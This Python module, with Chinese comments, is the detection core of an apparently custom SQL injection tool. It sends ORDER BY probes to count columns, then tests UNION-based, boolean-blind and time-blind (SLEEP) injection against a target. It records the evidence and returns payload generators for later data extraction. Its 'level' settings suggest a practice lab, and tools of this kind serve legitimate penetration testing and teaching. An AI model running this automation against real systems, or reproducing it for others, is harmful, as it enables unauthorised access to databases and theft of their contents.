"""注入检测：错误回显 / UNION / 布尔盲注三重判断。"""

from __future__ import annotations

from dataclasses import dataclass, field

from .client import Target
from .payloads import (
    COMMENT_CANDIDATES,
    MARK_A,
    MARK_A_TEXT,
    MARK_B,
    MARK_B_TEXT,
    Payloads,
)

TECH_UNION = "union"
TECH_BOOLEAN = "boolean"
TECH_TIME = "time"
TECH_ERROR = "error"

TECH_LABELS = {
    TECH_UNION: "UNION 联合查询注入",
    TECH_BOOLEAN: "布尔盲注",
    TECH_TIME: "时间盲注",
    TECH_ERROR: "报错注入（仅确认，未提取）",
}


@dataclass
class Finding:
    """检测结论。"""

    vulnerable: bool = False
    level: str = ""
    technique: str = ""
    columns: int = 2
    payloads: Payloads | None = None
    comment: str = "-- -"
    evidence: list[str] = field(default_factory=list)
    request_count: int = 0

    @property
    def technique_label(self) -> str:
        return TECH_LABELS.get(self.technique, self.technique or "无")


def _order_by_count(target: Target, console, max_columns: int) -> int | None:
    """用 ORDER BY 1..N 触发报错来推断查询列数。"""
    probe = Payloads(target.level)
    for index in range(1, max_columns + 1):
        result = target.result(probe.order_by(index))
        if result.errors:
            columns = index - 1
            console.debug(f"ORDER BY {index} 报错 -> 列数 {columns}")
            return columns if columns >= 1 else None
    return None


def _try_union(target: Target, console, columns_hint: int | None, max_columns: int):
    """尝试 UNION 注入，成功后返回 (列数, payload 生成器, 证据)。"""
    candidates = [columns_hint] if columns_hint else list(range(1, max_columns + 1))
    # 数字上下文（medium）不需要注释，避免重复请求
    comments = COMMENT_CANDIDATES if Payloads(target.level).quoted else COMMENT_CANDIDATES[:1]
    for comment in comments:
        for columns in candidates:
            payloads = Payloads(target.level, columns, comment)
            payload = payloads.union([MARK_A, MARK_B])
            result = target.result(payload)
            hit = any(
                MARK_A_TEXT in row[0] and MARK_B_TEXT in row[1] for row in result.rows
            )
            if hit:
                console.debug(f"UNION 注入生效: {payload}")
                return (
                    columns,
                    payloads,
                    f"UNION 回显生效（列数 {columns}，注释 {comment!r}）: {payload}",
                )
    return None


def _try_boolean(target: Target, console):
    """对比真/假条件的回显差异，确认布尔盲注可行。"""
    comments = COMMENT_CANDIDATES if Payloads(target.level).quoted else COMMENT_CANDIDATES[:1]
    for comment in comments:
        payloads = Payloads(target.level, comment=comment)
        true_result = target.result(payloads.boolean("1=1"))
        false_result = target.result(payloads.boolean("1=2"))
        if true_result.errors or false_result.errors:
            continue
        if true_result.rows and not false_result.rows:
            console.debug(f"布尔盲注生效: {payloads.boolean('1=1')}")
            return (
                payloads,
                f"布尔条件为真返回 {len(true_result.rows)} 行、为假返回 0 行"
                f"（注释 {comment!r}）",
            )
    return None


def _try_time(target: Target, console, sleep_seconds: float = 5.0, ratio: float = 0.6):
    """对比真/假条件的响应耗时，确认时间盲注可行。"""
    comments = COMMENT_CANDIDATES if Payloads(target.level).quoted else COMMENT_CANDIDATES[:1]
    threshold = sleep_seconds * ratio
    for comment in comments:
        payloads = Payloads(target.level, comment=comment)
        console.debug(f"时间盲注探针（SLEEP {sleep_seconds}s）...")
        false_result = target.result(payloads.time_false(sleep_seconds))
        true_result = target.result(payloads.time_true(sleep_seconds))
        if true_result.errors or false_result.errors:
            continue
        if true_result.elapsed >= threshold > false_result.elapsed:
            console.debug(
                f"时间盲注生效: 真 {true_result.elapsed:.2f}s / 假 {false_result.elapsed:.2f}s"
            )
            return (
                payloads,
                f"条件为真耗时 {true_result.elapsed:.2f}s，为假 {false_result.elapsed:.2f}s"
                f"（SLEEP({sleep_seconds})，注释 {comment!r}）",
            )
    return None


def detect(
    target: Target,
    console,
    columns_hint: int | None = None,
    max_columns: int = 10,
    technique: str = "auto",
    sleep_seconds: float = 5.0,
) -> Finding:
    """对目标做注入检测，返回结论。"""
    finding = Finding(level=target.level)

    baseline = target.result(Payloads(target.level).benign())
    console.debug(
        f"基线 id=1 -> {len(baseline.rows)} 行, 报错={baseline.errors!r}"
    )

    syntax = target.result(Payloads(target.level).syntax_probe())
    error_visible = bool(syntax.errors)
    if error_visible:
        console.debug(f"数据库报错回显: {syntax.errors[0][:160]}")

    columns = columns_hint or (_order_by_count(target, console, max_columns) if error_visible else None)
    if columns:
        console.debug(f"推断查询列数: {columns}")

    union_outcome = None
    if technique in ("auto", TECH_UNION):
        union_outcome = _try_union(target, console, columns, max_columns)

    if union_outcome:
        columns, payloads, evidence = union_outcome
        finding.vulnerable = True
        finding.technique = TECH_UNION
        finding.columns = columns
        finding.payloads = payloads
        finding.comment = payloads.comment
        finding.evidence.append(evidence)
        if error_visible:
            finding.evidence.append(f"数据库报错回显: {syntax.errors[0][:200]}")
        finding.request_count = target.request_count
        return finding

    boolean_outcome = None
    if technique in ("auto", TECH_BOOLEAN):
        boolean_outcome = _try_boolean(target, console)

    if boolean_outcome:
        payloads, evidence = boolean_outcome
        finding.vulnerable = True
        finding.technique = TECH_BOOLEAN
        finding.columns = columns or 2
        finding.payloads = payloads
        finding.comment = payloads.comment
        finding.evidence.append(evidence)
        if error_visible:
            finding.evidence.append(f"数据库报错回显: {syntax.errors[0][:200]}")
        finding.request_count = target.request_count
        return finding

    time_outcome = None
    if technique in ("auto", TECH_TIME):
        time_outcome = _try_time(target, console, sleep_seconds)

    if time_outcome:
        payloads, evidence = time_outcome
        finding.vulnerable = True
        finding.technique = TECH_TIME
        finding.columns = columns or 2
        finding.payloads = payloads
        finding.comment = payloads.comment
        finding.evidence.append(evidence)
        finding.request_count = target.request_count
        return finding

    if error_visible:
        finding.vulnerable = True
        finding.technique = TECH_ERROR
        finding.columns = columns or 2
        finding.payloads = Payloads(target.level, finding.columns)
        finding.evidence.append(f"语法探针触发了数据库报错: {syntax.errors[0][:200]}")

    finding.request_count = target.request_count
    return finding
